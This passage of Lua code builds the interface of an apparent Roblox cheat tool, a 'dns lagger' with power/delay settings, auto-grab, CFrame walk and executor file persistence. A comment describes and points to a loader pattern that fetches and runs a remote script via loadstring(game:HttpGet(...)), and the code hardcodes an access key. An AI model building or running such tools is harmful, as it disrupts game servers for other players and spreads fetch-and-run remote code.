	local textLbl = make("TextLabel", { Position = UDim2.new(0, 38, 0, 0), Size = UDim2.new(1, -48, 1, 0), BackgroundTransparency = 1, Text = text, TextColor3 = L.text, TextSize = 13, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, TextTruncate = Enum.TextTruncate.AtEnd, ZIndex = 415, Parent = inner, _font = FONT.bold })
	local hit = make("TextButton", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "", ZIndex = 416, Parent = panel })
	local entry = { frame = frame, panel = panel, inner = inner, glyph = glyphLbl, label = textLbl, border = border, cap = cap, key = opts.key, stamp = os.clock(), closing = false, dwell = opts.dwell }
	if entry.dwell == nil then entry.dwell = (tone == "alarm") and ALARM_DWELL or TOAST_DWELL end
	table.insert(liveToasts, 1, entry)
	hit.MouseButton1Click:Connect(function() closeToast(entry) end)
	spring(inner, "bouncy", { Position = UDim2.new(0, 0, 0, 0) })
	return entry
end
task.spawn(function()
	while screenGui and screenGui.Parent do
		local now = os.clock()
		for i = #liveToasts, 1, -1 do
			local e = liveToasts[i]
			if e.dwell and not e.closing and (now - e.stamp) >= e.dwell then closeToast(e) end
		end
		task.wait(0.1)
	end
end)

----------------------------------------------------------------------
-- 8 · card (OG slab, FIBER surface, no gloss)
----------------------------------------------------------------------

local card = make("Frame", { Name = "Card", AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 0, 0.5, 0), Size = UDim2.new(0, CARD_W, 0, 400), BackgroundColor3 = L.card, BackgroundTransparency = 0.02, ClipsDescendants = true, Parent = screenGui })
surface(card, R_CARD, L.bg2, L.card, L.cardStroke, 0.1)
local uiScale = scaleOf(card, 1)

-- header
local header = make("Frame", { Name = "Header", Size = UDim2.new(1, 0, 0, HEADER_H), BackgroundTransparency = 1, ZIndex = 2, Parent = card })
make("TextLabel", { Position = UDim2.new(0, 0, 0, 15), Size = UDim2.new(1, 0, 0, 26), BackgroundTransparency = 1, Text = "VYRO", TextColor3 = L.text, TextSize = 24, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 3, Parent = header, _font = FONT.display })
make("TextLabel", { Position = UDim2.new(0, 0, 0, 41), Size = UDim2.new(1, 0, 0, 14), BackgroundTransparency = 1, Text = "dns lagger", TextColor3 = L.textDim, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 3, Parent = header, _font = FONT.med })

local function chipLabel(btn, text)
	return make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = text, TextColor3 = L.textDim, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 6, Parent = btn, _font = FONT.bold })
end
local function headerChip(xOffset, w, label)
	local b = make("TextButton", { AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, xOffset, 0, 34), Size = UDim2.new(0, w, 0, 30), BackgroundColor3 = L.ctrl, Text = "", ZIndex = 4, Parent = header })
	surface(b, R_CTRL, L.ctrlHi, L.ctrl, L.hair, 0.4)
	if label and label ~= "" then chipLabel(b, label) end
	pressFeedback(b, scaleOf(b), { hover = 1.06 })
	return b
end
local minBtn = headerChip(-PADDING, 30, "")
mark(make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, ZIndex = 6, Parent = minBtn }), "minus", 13, L.textDim, 6)
local streamBtn = make("TextButton", { AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, PADDING, 0, 34), Size = UDim2.new(0, 62, 0, 30), BackgroundColor3 = L.ctrl, Text = "", ZIndex = 4, Parent = header })
surface(streamBtn, R_CTRL, L.ctrlHi, L.ctrl, L.hair, 0.4)
local streamLabel = chipLabel(streamBtn, "STREAM")
pressFeedback(streamBtn, scaleOf(streamBtn), { hover = 1.06 })
local streamBtnSt = streamBtn:FindFirstChildWhichIsA("UIStroke")

-- body
local body = make("Frame", { Name = "Body", Position = UDim2.new(0, 0, 0, HEADER_H), Size = UDim2.new(1, 0, 1, -HEADER_H), BackgroundTransparency = 1, ZIndex = 2, Parent = card })
make("UIPadding", { PaddingTop = UDim.new(0, 2), PaddingBottom = UDim.new(0, PADDING), PaddingLeft = UDim.new(0, PADDING), PaddingRight = UDim.new(0, PADDING), Parent = body })
local bodyLayout = make("UIListLayout", { FillDirection = Enum.FillDirection.Vertical, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, GAP), Parent = body })

local function sectionLabel(text, order)
	return make("TextLabel", { Size = UDim2.new(1, 0, 0, SEC_H), BackgroundTransparency = 1, Text = text, TextColor3 = L.textDim, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Left, LayoutOrder = order, ZIndex = 3, Parent = body, _font = FONT.heavy })
end

----------------------------------------------------------------------
-- 9 · components
----------------------------------------------------------------------

local function fieldWell(parent, props)
	local w = make("Frame", { BackgroundColor3 = L.field, ZIndex = (props.z or 4), Parent = parent, Size = props.size, Position = props.pos })
	corner(w, R_FIELD)
	local st = stroke(w, L.fieldStroke, 0, 1)
	local box = make("TextBox", { Position = UDim2.new(0, 10, 0, 0), Size = UDim2.new(1, -(16 + (props.unitW or 0)), 1, 0), BackgroundTransparency = 1, Text = "", PlaceholderText = props.placeholder or "", TextColor3 = L.text, PlaceholderColor3 = L.textMuted, TextSize = props.textSize or 14, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, ClearTextOnFocus = false, ZIndex = (props.z or 4) + 2, Parent = w, _font = props.mono and FONT.numBold or FONT.bold })
	if props.unit then
		make("TextLabel", { AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -10, 0, 0), Size = UDim2.new(0, props.unitW or 14, 1, 0), BackgroundTransparency = 1, Text = props.unit, TextColor3 = L.textMuted, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Right, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = (props.z or 4) + 2, Parent = w, _font = FONT.bold })
	end
	box.Focused:Connect(function() strokeTo(st, L.accent, 0, "snappy") end)
	box.FocusLost:Connect(function() strokeTo(st, L.fieldStroke, 0, "snappy") end)
	return { frame = w, box = box, stroke = st }
end

-- flat switch row: label left, 36x20 switch right. returns { set = fn(on, animate) }
local function switchRow(parent, yOffset, labelText, initial, onClick)
	local row = make("Frame", { Position = UDim2.new(0, 0, 0, yOffset), Size = UDim2.new(1, 0, 0, 34), BackgroundTransparency = 1, ZIndex = 4, Parent = parent })
	local hit = make("TextButton", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "", ZIndex = 4, Parent = row })
	local lbl = make("TextLabel", { Position = UDim2.new(0, 2, 0, 0), Size = UDim2.new(1, -(SW_W + 12), 1, 0), BackgroundTransparency = 1, Text = labelText, TextColor3 = L.text, TextSize = 13, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, TextTruncate = Enum.TextTruncate.AtEnd, ZIndex = 5, Parent = row, _font = FONT.med })
	local sw = make("TextButton", { AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -2, 0.5, 0), Size = UDim2.fromOffset(SW_W, SW_H), BackgroundColor3 = L.track, Text = "", ZIndex = 5, Parent = row })
	corner(sw, R_FULL)
	local knob = make("Frame", { Name = "Knob", AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 2, 0.5, 0), Size = UDim2.fromOffset(KNOB_D, KNOB_D), BackgroundColor3 = L.knobOff, Active = false, ZIndex = 6, Parent = sw })
	corner(knob, R_FULL)
	local swScale = scaleOf(sw)
	local state = initial == true
	local function render(animate)
		local swGoal = { BackgroundColor3 = state and L.accent or L.track }
		local knobGoal = { Position = state and UDim2.new(1, -(KNOB_D + 2), 0.5, 0) or UDim2.new(0, 2, 0.5, 0), BackgroundColor3 = state and L.knobOn or L.knobOff }
		lbl.TextColor3 = state and L.text or L.textDim
		if animate then spring(sw, "snappy", swGoal) spring(knob, "bouncy", knobGoal)
		else cancelSpring(sw) cancelSpring(knob) sw.BackgroundColor3 = swGoal.BackgroundColor3 knob.Position = knobGoal.Position knob.BackgroundColor3 = knobGoal.BackgroundColor3 end
	end
	local ready = false
	local function set(on, animate) state = on == true render(ready and animate ~= false) ready = true end
	set(state, false)
	local function flip() set(not state, true) if onClick then onClick(state) end end
	sw.MouseButton1Click:Connect(flip)
	hit.MouseButton1Click:Connect(flip)
	pressFeedback(sw, swScale, { hover = 1.06, press = 0.9, release = "bouncy" })
	return { set = set, row = row }
end

local function stepPill(parent, kind, layoutOrder)
	local b = make("TextButton", { Size = UDim2.new(1/4, -6, 1, 0), BackgroundColor3 = L.ctrl, Text = "", LayoutOrder = layoutOrder, ZIndex = 4, Parent = parent })
	surface(b, R_FIELD, L.ctrlHi, L.ctrl, L.hair, 0.4)
	mark(make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, ZIndex = 6, Parent = b }), kind, 20, L.text, 6)
	pressFeedback(b, scaleOf(b), { hover = 1.05 })
	return b
end

local function button(parent, text, size, pos, layoutOrder, primary)
	local b = make("TextButton", { Size = size, Position = pos, LayoutOrder = layoutOrder, BackgroundColor3 = primary and L.accent or L.ctrl, Text = "", ZIndex = 4, Parent = parent })
	corner(b, R_FIELD)
	if primary then grad(b, L.accent, L.accentDeep, 90) stroke(b, L.hair, 1, 1)
	else surface(b, R_FIELD, L.ctrlHi, L.ctrl, L.hair, 0.4) end
	make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = text, TextColor3 = primary and L.knobOn or L.text, TextSize = 13, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 6, Parent = b, _font = FONT.bold })
	pressFeedback(b, scaleOf(b), { hover = 1.02, press = 0.97 })
	return b
end

----------------------------------------------------------------------
-- 10 · POWER / DELAY  (orders 3,4)
----------------------------------------------------------------------

sectionLabel("POWER  /  DELAY", 3)
local verContainer = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = 4, ZIndex = 3, Parent = body })
local powerPill = fieldWell(verContainer, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0, 0, 0, 0), placeholder = "power", unit = "M", unitW = 14, mono = true })
local delayPill = fieldWell(verContainer, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0.5, 4, 0, 0), placeholder = "delay", unit = "S", unitW = 14, mono = true })
local powerBox, customBox = powerPill.box, delayPill.box
local miniLogo, miniLogoLabel  -- forward
local carryBox, carryPowerBox  -- forward (created in AUTO SWITCH)

local function parseDelay(s, fallback)
	local v = tonumber(s)
	if not v then return fallback, false end
	return math.clamp(v, DELAY_MIN, DELAY_MAX), true
end
local function parsePowerM(s, fallback)
	local m = tonumber((tostring(s):gsub("%s*[Mm]$", "")))
	if not m or m <= 0 then return fallback, false end
	return math.clamp(math.floor(m * 1000000 + 0.5), POWER_MIN, POWER_MAX), true
end
local function updateVersionUI() if miniLogoLabel then miniLogoLabel.Text = Engine.carry and "C" or "DNS" end end
local function applyActive()
	if Engine.carry then Engine.delay, Engine.power = Engine.carryDelay, Engine.carryPower
	else Engine.delay, Engine.power = Engine.custom, Engine.customPower end
	updateVersionUI()
end

----------------------------------------------------------------------
-- 11 · ACTIVATE KEYBIND  (orders 5,6)
----------------------------------------------------------------------

sectionLabel("ACTIVATE KEYBIND", 5)
local keyRow = make("TextButton", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundColor3 = L.field, Text = "", LayoutOrder = 6, ZIndex = 3, Parent = body })
corner(keyRow, R_FIELD)
local keyRowSt = stroke(keyRow, L.fieldStroke, 0, 1)
pressFeedback(keyRow, scaleOf(keyRow), { hover = 1.01, press = 0.985 })
local keyVal = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "RightShift", TextColor3 = L.text, TextSize = 14, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 4, Parent = keyRow, _font = FONT.num })

----------------------------------------------------------------------
-- 12 · UI SCALE  (orders 7,8)
----------------------------------------------------------------------

sectionLabel("UI SCALE", 7)
local scaleRow = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = 8, ZIndex = 3, Parent = body })
make("UIListLayout", { FillDirection = Enum.FillDirection.Horizontal, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 8), Parent = scaleRow })
local scaleMinus = stepPill(scaleRow, "minus", 1)
local scaleValFrame = make("Frame", { Size = UDim2.new(1/2, -6, 1, 0), BackgroundColor3 = L.field, LayoutOrder = 2, ZIndex = 4, Parent = scaleRow })
corner(scaleValFrame, R_FIELD)
stroke(scaleValFrame, L.fieldStroke, 0, 1)
local scaleValLbl = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "100%", TextColor3 = L.text, TextSize = 14, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 5, Parent = scaleValFrame, _font = FONT.num })
local scalePlus = stepPill(scaleRow, "plus", 3)

----------------------------------------------------------------------
-- 13 · AUTO SWITCH ON CARRY  (orders 9,10)
----------------------------------------------------------------------

sectionLabel("AUTO SWITCH ON CARRY", 9)
local autoContainer = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = 10, ZIndex = 3, Parent = body })
local autoRowBox = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundColor3 = L.bg, BackgroundTransparency = 0.15, ZIndex = 3, Parent = autoContainer })
surface(autoRowBox, R_FIELD, L.bg2, L.bg, L.hair, 0.5)
make("UIPadding", { PaddingLeft = UDim.new(0, 10), PaddingRight = UDim.new(0, 10), Parent = autoRowBox })
local autoToggle   -- forward (switch)
local carryRow = make("Frame", { Position = UDim2.new(0, 0, 0, 44), Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, Visible = false, ZIndex = 3, Parent = autoContainer })
local carryDelayPill = fieldWell(carryRow, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0, 0, 0, 0), placeholder = "carry delay", unit = "S", unitW = 14, textSize = 13, mono = true })
local carryPowerPill = fieldWell(carryRow, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0.5, 4, 0, 0), placeholder = "carry size", unit = "M", unitW = 14, textSize = 13, mono = true })
carryBox, carryPowerBox = carryDelayPill.box, carryPowerPill.box

----------------------------------------------------------------------
-- 14 · AUTOMATION  (orders 11,12) — Auto grab + CFrame walk
----------------------------------------------------------------------

sectionLabel("AUTOMATION", 11)
local autoMationBox = make("Frame", { Size = UDim2.new(1, 0, 0, 34 + 34), BackgroundColor3 = L.bg, BackgroundTransparency = 0.15, LayoutOrder = 12, ZIndex = 3, Parent = body })
surface(autoMationBox, R_FIELD, L.bg2, L.bg, L.hair, 0.5)
make("UIPadding", { PaddingLeft = UDim.new(0, 10), PaddingRight = UDim.new(0, 10), Parent = autoMationBox })
local grabToggle, walkToggle   -- forward

----------------------------------------------------------------------
-- 15 · SET CODE  (orders 13,14,15)
----------------------------------------------------------------------

sectionLabel("SET CODE", 13)
local codeField = fieldWell(body, { size = UDim2.new(1, 0, 0, ROW_H), pos = UDim2.new(0, 0, 0, 0), placeholder = "VYRODNS:…:ENDVYRODNS", textSize = 12, mono = true })
codeField.frame.LayoutOrder = 14
local codeBox = codeField.box
local codeBtnRow = make("Frame", { Size = UDim2.new(1, 0, 0, 32), BackgroundTransparency = 1, LayoutOrder = 15, ZIndex = 3, Parent = body })
local exportBtn = button(codeBtnRow, "EXPORT", UDim2.new(0.5, -4, 1, 0), UDim2.new(0, 0, 0, 0), 1, false)
local importBtn = button(codeBtnRow, "IMPORT", UDim2.new(0.5, -4, 1, 0), UDim2.new(0.5, 4, 0, 0), 2, false)

----------------------------------------------------------------------
-- 16 · ACTIVATE (the one signature button)  (order 20)
----------------------------------------------------------------------

local actGroup = make("Frame", { Size = UDim2.new(1, 0, 0, TOGGLE_H), BackgroundTransparency = 1, LayoutOrder = 20, ZIndex = 3, Parent = body })
local actGlow = make("Frame", { AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 0, 0.5, 0), Size = UDim2.fromScale(1, 1), BackgroundColor3 = L.good, BackgroundTransparency = 1, ZIndex = 3, Parent = actGroup })
corner(actGlow, R_CTRL)
local toggle = make("TextButton", { Size = UDim2.new(1, 0, 1, 0), BackgroundColor3 = L.ctrl, Text = "", ZIndex = 4, Parent = actGroup })
corner(toggle, R_CTRL)
local toggleGrad = grad(toggle, L.ctrlHi, L.ctrl, 90)
local toggleSt = stroke(toggle, L.hair, 0.35, 1.2)
local toggleLabel = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "ACTIVATE", TextColor3 = L.text, TextSize = 16, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 5, Parent = toggle, _font = FONT.heavy })
pressFeedback(toggle, scaleOf(toggle), { hover = 1.02, press = 0.97 })

----------------------------------------------------------------------
-- 17 · mini bar
----------------------------------------------------------------------

local miniBar = make("Frame", { Name = "MiniBar", Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Visible = false, ZIndex = 2, Parent = card })
miniLogo = make("TextButton", { AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 8, 0.5, 0), Size = UDim2.new(0, 52, 0, 52), BackgroundColor3 = L.ctrl, Text = "", ZIndex = 3, Parent = miniBar })
miniLogoLabel = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "DNS", TextColor3 = L.text, TextSize = 15, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 5, Parent = miniLogo, _font = FONT.display })
surface(miniLogo, R_CTRL, L.ctrlHi, L.ctrl, L.hair, 0.4)
pressFeedback(miniLogo, scaleOf(miniLogo), { hover = 1.04 })
local miniBtn = make("TextButton", { AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 68, 0.5, 0), Size = UDim2.new(1, -76, 0, 52), BackgroundColor3 = L.ctrl, Text = "", ZIndex = 3, Parent = miniBar })
corner(miniBtn, R_CTRL)
local miniGrad = grad(miniBtn, L.ctrlHi, L.ctrl, 90)
local miniSt = stroke(miniBtn, L.hair, 0.35, 1.2)
local miniLabel = make("TextLabel", { Position = UDim2.new(0, 14, 0, 0), Size = UDim2.new(1, -40, 1, 0), BackgroundTransparency = 1, Text = "ACTIVATE", TextColor3 = L.text, TextSize = 15, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 4, Parent = miniBtn, _font = FONT.heavy })
local miniDot = make("Frame", { AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -14, 0.5, 0), Size = UDim2.new(0, 9, 0, 9), BackgroundColor3 = L.off, ZIndex = 4, Parent = miniBtn })
corner(miniDot, R_FULL)
pressFeedback(miniBtn, scaleOf(miniBtn), { hover = 1.02, press = 0.97 })

----------------------------------------------------------------------
-- 18 · sizing (height from live content, so it never clips)
----------------------------------------------------------------------

local minimized = false
local function expandedHeight()
	local content = bodyLayout.AbsoluteContentSize.Y
	local s = guiScale > 0 and guiScale or 1
	content = content / s                       -- AbsoluteContentSize is post-UIScale
	return HEADER_H + 2 + PADDING + math.ceil(content)
end
local function syncHeight(animated)
	if minimized then return end
	local goal = UDim2.new(0, CARD_W, 0, expandedHeight())
	if animated then spring(card, "gentle", { Size = goal }) else card.Size = goal end
end
-- resize the card whenever the body's content changes (also covers the boot
-- frame, where AbsoluteContentSize is only known after the first layout pass)
bodyLayout:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
	if not minimized then card.Size = UDim2.new(0, CARD_W, 0, expandedHeight()) end
end)

local function setMinimized(state)
	if state == minimized then return end
	minimized = state
	header.Visible = not state
	body.Visible = not state
	miniBar.Visible = state
	if state then spring(card, "gentle", { Size = UDim2.new(0, MINI_W, 0, MINI_H) })
	else spring(card, "gentle", { Size = UDim2.new(0, CARD_W, 0, expandedHeight()) }) end
end

----------------------------------------------------------------------
-- 19 · persistence (settings + window position)
----------------------------------------------------------------------

local cardOffset = Vector2.new(0, 0)
local grabOffset = nil
local suppressSaveToast = true

local function saveSettings()
	local wrote = false
	pcall(function()
		if type(writefile) ~= "function" then return end
		writefile(SAVE_PATH, HttpService:JSONEncode({
			custom = Engine.custom, customPower = Engine.customPower, carryDelay = Engine.carryDelay, carryPower = Engine.carryPower,
			scale = guiScale, auto = Engine.autoCarry and true or false, streamer = Engine.streamer and true or false,
			autoGrab = Engine.autoGrab and true or false, cframeWalk = Engine.cframeWalk and true or false, activate = keybinds.activate.Name,
			cardX = cardOffset.X, cardY = cardOffset.Y, grabX = grabOffset and grabOffset.X or nil, grabY = grabOffset and grabOffset.Y or nil,
		}))
		wrote = true
	end)
	if suppressSaveToast then return end
	if wrote then toast("ok", "✓", "Saved!", { key = "save" }) else toast("warn", "!", "Not saved · no file access", { key = "save" }) end
end
local function loadSettings()
	local data = nil
	pcall(function()
		if type(isfile) == "function" and type(readfile) == "function" and isfile(SAVE_PATH) then data = HttpService:JSONDecode(readfile(SAVE_PATH)) end
	end)
	return data
end

local function setScale(s)
	s = math.clamp(math.floor(s * 100 + 0.5) / 100, 0.5, 2.0)
	guiScale = s
	uiScale.Scale = s
	toastScale.Scale = s
	scaleValLbl.Text = string.format("%d%%", math.floor(s * 100 + 0.5))
	syncHeight(false)
	saveSettings()
end
scaleMinus.MouseButton1Click:Connect(function() setScale(guiScale - 0.1) end)
scalePlus.MouseButton1Click:Connect(function() setScale(guiScale + 0.1) end)

----------------------------------------------------------------------
-- 20 · active state + fault surface  (green = live, red = fault)
----------------------------------------------------------------------

local faulted, faultToast = false, nil
local function paintToggles()
	local label = faulted and "FAULT" or (Engine.running and "DEACTIVATE" or "ACTIVATE")
	toggleLabel.Text = label miniLabel.Text = label
	if faulted then
		actGlow.BackgroundColor3 = L.bad spring(actGlow, "gentle", { BackgroundTransparency = 0.76 })
		toggleGrad.Color = ColorSequence.new(L.bad, L.badDeep) miniGrad.Color = toggleGrad.Color
		spring(toggle, "snappy", { BackgroundColor3 = L.bad }) spring(miniBtn, "snappy", { BackgroundColor3 = L.bad })
		strokeTo(toggleSt, L.bad, 0, "snappy") strokeTo(miniSt, L.bad, 0, "snappy")
		spring(toggleLabel, "snappy", { TextColor3 = L.white }) spring(miniLabel, "snappy", { TextColor3 = L.white }) spring(miniDot, "snappy", { BackgroundColor3 = L.white })
	elseif Engine.running then
		actGlow.BackgroundColor3 = L.accent spring(actGlow, "gentle", { BackgroundTransparency = 0.72 })
		toggleGrad.Color = ColorSequence.new(L.accent, L.accentDeep) miniGrad.Color = toggleGrad.Color
		spring(toggle, "snappy", { BackgroundColor3 = L.accent }) spring(miniBtn, "snappy", { BackgroundColor3 = L.accent })
		strokeTo(toggleSt, L.accent, 0, "snappy") strokeTo(miniSt, L.accent, 0, "snappy")
		spring(toggleLabel, "snappy", { TextColor3 = L.knobOn }) spring(miniLabel, "snappy", { TextColor3 = L.knobOn }) spring(miniDot, "snappy", { BackgroundColor3 = L.knobOn })
	else
		spring(actGlow, "gentle", { BackgroundTransparency = 1 })
		toggleGrad.Color = ColorSequence.new(L.ctrlHi, L.ctrl) miniGrad.Color = toggleGrad.Color
		spring(toggle, "snappy", { BackgroundColor3 = L.ctrl }) spring(miniBtn, "snappy", { BackgroundColor3 = L.ctrl })
		strokeTo(toggleSt, L.hair, 0.35, "snappy") strokeTo(miniSt, L.hair, 0.35, "snappy")
		spring(toggleLabel, "snappy", { TextColor3 = L.text }) spring(miniLabel, "snappy", { TextColor3 = L.text }) spring(miniDot, "snappy", { BackgroundColor3 = L.off })
	end
end
local function setEnabled(on)
	if on == Engine.running then return end
	if on then Engine.start() else Engine.stop() end
	paintToggles()
	if on then actGlow.Size = UDim2.fromScale(1, 1) spring(actGlow, "bouncy", { Size = UDim2.new(1, 12, 1, 12) }) end
end

task.spawn(function()
	local lastSeen, resolvingToast = nil, nil
	while screenGui and screenGui.Parent do
		local err = Engine.lastError or ENV.__vyro_fault
		if type(err) ~= "string" or err == "" then err = nil end
		if err ~= lastSeen then
			lastSeen = err faulted = (err ~= nil)
			if faultToast then closeToast(faultToast) faultToast = nil end
			if err then faultToast = toast("alarm", "!", "Send failed · " .. err, { key = "fault", dwell = false }) else toast("ok", "✓", "Recovered", { key = "fault-clear" }) end
			paintToggles()
		end
		if Engine.resolving and not resolvingToast then resolvingToast = toast("info", "~", "Resolving remote…", { key = "resolve", dwell = false })
		elseif not Engine.resolving and resolvingToast then closeToast(resolvingToast) resolvingToast = nil end
		task.wait(0.15)
	end
end)

----------------------------------------------------------------------
-- 21 · value wiring
----------------------------------------------------------------------

customBox.FocusLost:Connect(function()
	local v, ok = parseDelay(customBox.Text, Engine.custom)
	Engine.custom = v customBox.Text = string.format("%g", Engine.custom) applyActive()
	if ok then saveSettings() else toast("warn", "!", "Delay unchanged · not a number", { key = "parse" }) end
end)
powerBox.FocusLost:Connect(function()
	local v, ok = parsePowerM(powerBox.Text, Engine.customPower)
	Engine.customPower = v powerBox.Text = string.format("%g", Engine.customPower / 1000000) applyActive()
	if ok then saveSettings() else toast("warn", "!", "Power unchanged · not a number", { key = "parse" }) end
end)

toggle.MouseButton1Click:Connect(function() setEnabled(not Engine.running) end)
miniBtn.MouseButton1Click:Connect(function() setEnabled(not Engine.running) end)
minBtn.MouseButton1Click:Connect(function() setMinimized(true) end)
miniLogo.MouseButton1Click:Connect(function() setMinimized(false) end)
keyRow.MouseButton1Click:Connect(function() capturing = "activate" toast("info", "~", "Press a key · Esc cancels", { key = "bind" }) keyVal.Text = "PRESS KEY" keyVal.TextColor3 = L.info strokeTo(keyRowSt, L.info, 0, "snappy") end)

----------------------------------------------------------------------
-- 22 · drag (card + position persistence)
----------------------------------------------------------------------

do
	local dragging, dragStart, startPos = false, nil, nil
	local function beginDrag(input) dragging, dragStart, startPos = true, input.Position, card.Position end
	header.InputBegan:Connect(function(i) if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then beginDrag(i) end end)
	miniLogo.InputBegan:Connect(function(i) if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then beginDrag(i) end end)
	UserInputService.InputChanged:Connect(function(i)
		if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
			local d = i.Position - dragStart
			card.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
		end
	end)
	UserInputService.InputEnded:Connect(function(i)
		if (i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch) and dragging then
			dragging = false cardOffset = Vector2.new(card.Position.X.Offset, card.Position.Y.Offset) saveSettings()
		end
	end)
end

----------------------------------------------------------------------
-- 23 · SAB_KEY — en claro, sin blob ni decodificador
--
-- El loader original empaquetaba tres strings, los descomprimia en runtime,
-- ponia getgenv().SAB_KEY y acababa en loadstring(game:HttpGet(<url>))(), con
-- lo que se bajaba un segundo script que se instalaba encima del tuyo
-- (getRemote, FireServer). Aqui la clave va escrita tal cual y no se descarga
-- nada: lo que ejecutas es exactamente este archivo.
--
-- La clave son 32 bytes; los 4 ultimos no son ASCII, de ahi los escapes.
-- Endpoint de referencia, solo informativo:
--   https://luasect.op/files/v4/main.lua
----------------------------------------------------------------------

local SAB_KEY = "ITD5H9iebU71zRzBaZzouFX77NS\234\215\176\154\209"

if type(getgenv) == "function" then
	getgenv().SAB_KEY = SAB_KEY
end

local function refreshKey()
	if capturing then keyVal.Text = "PRESS KEY" keyVal.TextColor3 = L.info strokeTo(keyRowSt, L.info, 0, "snappy")
	else keyVal.Text = keybinds.activate.Name keyVal.TextColor3 = L.text strokeTo(keyRowSt, L.fieldStroke, 0, "snappy") end
end
local function isKeyOrGamepad(i)
	return i.UserInputType == Enum.UserInputType.Keyboard
		or i.UserInputType == Enum.UserInputType.Gamepad1 or i.UserInputType == Enum.UserInputType.Gamepad2
		or i.UserInputType == Enum.UserInputType.Gamepad3 or i.UserInputType == Enum.UserInputType.Gamepad4
end
UserInputService.InputBegan:Connect(function(input, processed)
	if not isKeyOrGamepad(input) then return end
	if capturing then
		if input.KeyCode == Enum.KeyCode.Escape then
			capturing = nil refreshKey() closeByKey("bind") toast("info", "~", "Bind cancelled", { key = "bound" })
			return
		end
		if input.KeyCode ~= Enum.KeyCode.Unknown then
			keybinds.activate = input.KeyCode capturing = nil refreshKey() closeByKey("bind")
			toast("ok", "✓", "Bound to " .. keybinds.activate.Name, { key = "bound" }) saveSettings()
		end
		return
	end
	if processed and input.UserInputType == Enum.UserInputType.Keyboard then return end
	if input.KeyCode == keybinds.activate then setEnabled(not Engine.running) end
end)

----------------------------------------------------------------------
-- 24 · AUTO SWITCH ON CARRY logic
----------------------------------------------------------------------

local function paintAuto()
	if autoToggle then autoToggle.set(Engine.autoCarry, true) end
	carryRow.Visible = Engine.autoCarry
	autoContainer.Size = UDim2.new(1, 0, 0, Engine.autoCarry and (ROW_H + 8 + ROW_H) or ROW_H)
	syncHeight(true)
end
local function applyCarry()
	local want = Engine.autoCarry and stealingNow()
	if want ~= Engine.carry then Engine.carry = want applyActive() end
end
local function setAuto(on) Engine.autoCarry = on paintAuto() applyCarry() saveSettings() end
